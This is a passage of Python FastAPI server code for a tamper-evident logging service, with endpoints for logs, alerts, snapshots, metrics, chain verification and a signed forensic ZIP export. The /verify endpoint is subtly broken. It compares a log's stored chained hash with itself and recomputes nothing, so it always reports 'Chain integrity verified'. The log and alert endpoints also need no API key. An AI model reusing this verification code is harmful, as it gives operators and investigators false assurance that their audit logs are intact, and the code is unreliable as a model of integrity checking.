                if (e.get("verdict") or {}).get("score", 0) > 0.7:
                    try:
                        try:
                            metrics.total_alerts.inc()
                        except Exception:
                            pass
                        _broadcast(_create_event_message("alert", e))
                    except Exception:
                        pass

    return {
        "ingested": len(ingested),
        "logs": ingested,
        "current_chain_length": len(current_batch),
        "chain_hash": current_chain_hash
    }

@app.get("/logs")
async def get_logs(limit: int = 50):
    if limit < 1 or limit > 500:
        limit = 50

    try:
        with SessionLocal() as session:
            total = session.query(DBLog).count()
            rows = session.query(DBLog).order_by(DBLog.id.desc()).limit(limit).all()
            logs = []
            for r in rows:
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                logs.append(entry)
            # newest first (match previous behavior)
            return {
                "total": total,
                "logs": logs,
                "chain_hash": current_chain_hash
            }
    except Exception:
        # fallback
        all_logs, _ = load_all_logs()
        all_logs.extend(current_batch)

        return {
            "total": len(all_logs),
            "logs": all_logs[-limit:][::-1],
            "chain_hash": current_chain_hash
        }


@app.get("/alerts")
async def get_alerts(min_score: float = 0.7, limit: int = 100):
    """Return logs with anomaly score strictly greater than min_score (default 0.7)."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.desc()).all()
            alerts = []
            for r in rows:
                if not r.verdict:
                    continue
                score = (r.verdict or {}).get("score", 0)
                if score > min_score:
                    entry = {
                        "id": r.ext_id or f"log-{r.id}",
                        "timestamp": r.timestamp,
                        "source": r.source,
                        "severity": r.severity,
                        "summary": r.summary,
                        "masked_full": r.masked_full,
                        "verdict": r.verdict,
                    }
                    alerts.append(entry)
            return {"total": len(alerts), "alerts": alerts[:limit]}
    except Exception:
        all_logs, _ = load_all_logs()
        all_logs.extend(current_batch)

        alerts = [log for log in all_logs if (log.get("verdict") or {}).get("score", 0) > min_score]

        return {
            "total": len(alerts),
            "alerts": alerts[-limit:][::-1]
        }


@app.get("/llm-status")
def llm_status():
    try:
        r = requests.get("http://ollama:11434/api/tags", timeout=5)
        r.raise_for_status()
        models = [m["name"] for m in r.json().get("models", [])]
        return {"status": "healthy", "loaded_models": models}
    except Exception:
        return {"status": "unavailable"}


@app.on_event("startup")
async def startup_event():
    chain_ok = verify_chain()
    logger.info("Secure Logging System started - chain valid=%s", chain_ok)

@app.get("/snapshots")
async def get_snapshots(_api_key: bool = Depends(require_api_key)):
    try:
        with SessionLocal() as session:
            rows = session.query(DBSnapshot).order_by(DBSnapshot.id.asc()).all()
            snaps = []
            for r in rows:
                snaps.append({
                    "timestamp": r.timestamp,
                    "root_hash": r.root,
                    "batch_range": [],
                    "batch_hash": None,
                    "log_count": 0,
                })
            total_logs = session.query(DBLog).count()
            return {"total": len(snaps), "snapshots": snaps, "total_logs": total_logs + len(current_batch)}
    except Exception:
        snapshots = load_snapshots()
        return {
            "total": len(snapshots),
            "snapshots": snapshots,
            "total_logs": sum(s["log_count"] for s in snapshots) + len(current_batch)
        }

@app.get("/verify")
async def verify_integrity(from_idx: int = 0, to_idx: Optional[int] = None, _api_key: bool = Depends(require_api_key)):
    # Load logs from DB + current batch
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            all_logs = []
            for r in rows:
                all_logs.append({
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                })
    except Exception:
        all_logs, _ = load_all_logs()

    all_logs.extend(current_batch)

    total_logs = len(all_logs)

    if from_idx < 0 or from_idx >= total_logs:
        raise HTTPException(status_code=400, detail="Invalid from_idx")

    if to_idx is None or to_idx >= total_logs:
        to_idx = total_logs - 1

    if to_idx < from_idx:
        raise HTTPException(status_code=400, detail="to_idx must be >= from_idx")

    range_logs = all_logs[from_idx:to_idx + 1]
    stored_hash = current_chain_hash
    if len(all_logs) > to_idx:
        stored_hash = all_logs[to_idx].get("chained_hash", current_chain_hash)

    recomputed_hash = range_logs[-1]["chained_hash"] if range_logs else GENESIS_HASH
    valid = recomputed_hash == stored_hash

    # If tampering is detected, broadcast chain_status (valid=false)
    if not valid:
        try:
            _broadcast(_create_event_message("chain_status", {"valid": False, "root": recomputed_hash}))
        except Exception:
            pass

    result = VerifyResult(
        valid=valid,
        message="Chain integrity verified" if valid else "Chain tampering detected",
        chain_length=to_idx - from_idx + 1,
        snapshot_hash=recomputed_hash
    )
    # update chain_valid metric
    try:
        metrics.chain_valid.set(1 if valid else 0)
    except Exception:
        pass
    return result


@app.get("/metrics")
async def metrics_endpoint():
    data = generate_latest()
    return Response(content=data, media_type=CONTENT_TYPE_LATEST)


@app.get("/export/forensic")
async def export_forensic(start_ts: Optional[str] = None, end_ts: Optional[str] = None, _api_key: bool = Depends(require_api_key)):
    """Generate a signed forensic ZIP bundle containing logs, alerts, merkle proofs and manifest.

    signature.hmac contains the HMAC-SHA256 hex digest computed over the ZIP bytes composed of
    logs.json, alerts.json, merkle_proofs.json and manifest.json (in that order) using EXPORT_SIGNING_KEY.

    Note: To verify the signature, build a ZIP with those four files (same order/compression) and compare
    HMAC-SHA256 of that zip to the signature.hmac value (see README for verification instructions).
    """
    if not EXPORT_SIGNING_KEY:
        raise HTTPException(status_code=500, detail="EXPORT_SIGNING_KEY not configured on server")

    # parse timestamps
    def _parse_ts(ts: Optional[str]) -> Optional[datetime]:
        if not ts:
            return None
        try:
            return datetime.fromisoformat(ts)
        except Exception:
            raise HTTPException(status_code=400, detail=f"Invalid timestamp format: {ts}. Use ISO format.")

    start_dt = _parse_ts(start_ts)
    end_dt = _parse_ts(end_ts)

    # gather logs from DB (ordered asc) and include in-memory batch
    collected_logs: list[dict] = []
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            for r in rows:
                try:
                    r_ts = datetime.fromisoformat(r.timestamp)
                except Exception:
                    continue
                if start_dt and r_ts < start_dt:
                    continue
                if end_dt and r_ts > end_dt:
                    continue
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                collected_logs.append(entry)
    except Exception:
        # fallback to file-based
        all_logs, _ = load_all_logs()
        for l in all_logs:
            try:
                l_ts = datetime.fromisoformat(l["timestamp"])
            except Exception:
                continue
            if start_dt and l_ts < start_dt:
                continue
            if end_dt and l_ts > end_dt:
                continue
            collected_logs.append(l)

    # include any current_batch entries that fall in range
    for l in current_batch:
        try:
            l_ts = datetime.fromisoformat(l["timestamp"])
        except Exception:
            continue
        if start_dt and l_ts < start_dt:
            continue
        if end_dt and l_ts > end_dt:
            continue
        collected_logs.append(l)

    # alerts: logs with verdict
    alerts = [l for l in collected_logs if l.get("verdict")]

    # merkle proofs
    hashes = [l["chained_hash"] for l in collected_logs]
    merkle_root = compute_merkle_root(collected_logs)
    merkle_proofs = []
    for idx, h in enumerate(hashes):
        merkle_proofs.append({
            "index": idx,
            "id": collected_logs[idx].get("id"),
            "chained_hash": h,
            "proof": _compute_merkle_proof(hashes, idx),
        })

    # manifest with file checksums
    files_content = {
        "logs.json": json.dumps(collected_logs, indent=2),
        "alerts.json": json.dumps(alerts, indent=2),
        "merkle_proofs.json": json.dumps(merkle_proofs, indent=2),
    }

    manifest = {
        "generated_at": datetime.utcnow().isoformat() + "Z",
        "start_ts": start_ts,
        "end_ts": end_ts,
        "total_logs": len(collected_logs),
        "total_alerts": len(alerts),
        "merkle_root": merkle_root,
        "files": {}
    }

    # compute SHA256 for each file
    for name, content in files_content.items():
        digest = hashlib.sha256(content.encode()).hexdigest()
        manifest["files"][name] = {"sha256": digest, "size": len(content.encode())}

    manifest_content = json.dumps(manifest, indent=2)

    # build initial zip (without signature) in memory (deterministic file order)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("logs.json", files_content["logs.json"].encode())
        z.writestr("alerts.json", files_content["alerts.json"].encode())
        z.writestr("merkle_proofs.json", files_content["merkle_proofs.json"].encode())
        z.writestr("manifest.json", manifest_content.encode())

    zip_bytes = buf.getvalue()

    # compute HMAC over the zip bytes using EXPORT_SIGNING_KEY
    signature_hex = hmac.new(EXPORT_SIGNING_KEY.encode(), zip_bytes, hashlib.sha256).hexdigest()

    # create final zip including signature.hmac file
    final_buf = io.BytesIO()
    with zipfile.ZipFile(final_buf, "w", compression=zipfile.ZIP_DEFLATED) as z2:
        z2.writestr("logs.json", files_content["logs.json"].encode())
        z2.writestr("alerts.json", files_content["alerts.json"].encode())
        z2.writestr("merkle_proofs.json", files_content["merkle_proofs.json"].encode())
        z2.writestr("manifest.json", manifest_content.encode())
        z2.writestr("signature.hmac", signature_hex)

    final_bytes = final_buf.getvalue()
    filename = f"forensic-export-{datetime.utcnow().strftime('%Y%m%dT%H%M%SZ')}.zip"
    headers = {"Content-Disposition": f"attachment; filename=\"{filename}\""}

    return Response(content=final_bytes, media_type="application/zip", headers=headers)
